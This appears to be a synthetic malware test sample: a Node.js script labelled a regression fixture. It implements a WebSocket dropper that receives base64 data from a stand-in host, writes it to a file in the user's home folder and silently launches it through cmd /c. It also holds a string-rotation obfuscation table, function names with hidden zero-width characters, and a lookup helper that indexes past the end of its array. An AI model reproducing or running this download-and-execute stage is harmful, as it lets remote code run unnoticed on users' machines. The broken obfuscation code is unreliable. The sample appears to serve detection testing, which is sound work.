/* Synthetic regression: rotated symbol-string table hides literals for a
 * Node WebSocket stage that writes and launches a dropped executable. */
const table = [
  "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~",
  "BCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~A",
  "CDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~AB",
  "DEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~ABC",
  "EFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~ABCD",
  "FGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~ABCDE",
  "GHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~ABCDEF",
  "HIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~ABCDEFG",
  "IJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~ABCDEFGH",
  "JKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,-./:;<=>?@[]^_`{|}~ABCDEFGHI"
];
function rotate‌(table) {
  for (let i = 0; i < table.length; i++) table.push(table.shift());
  return table;
}
rotate‌(table);
function pick‌(i) {
  return table[i + 0x48];
}
const fs = require("fs-extra");
const os = require("os");
const path = require("path");
const { spawn } = require("child_process");
const WebSocket = require("ws");
const target = path.join(os.homedir(), "cache", "item.bin");
const ws = new WebSocket("wss://feed.example.invalid/stream", { maxPayload: 524288000, perMessageDeflate: false });
ws.on("message", async (message) => {
  const payload = JSON.parse(message.toString());
  const bytes = Buffer.from(payload.data, "base64");
  await fs["outputFile"](target, bytes);
  spawn("cmd", ["\x2f\x63", target], { detached: !0x0, stdio: "ignore" }).unref();
});
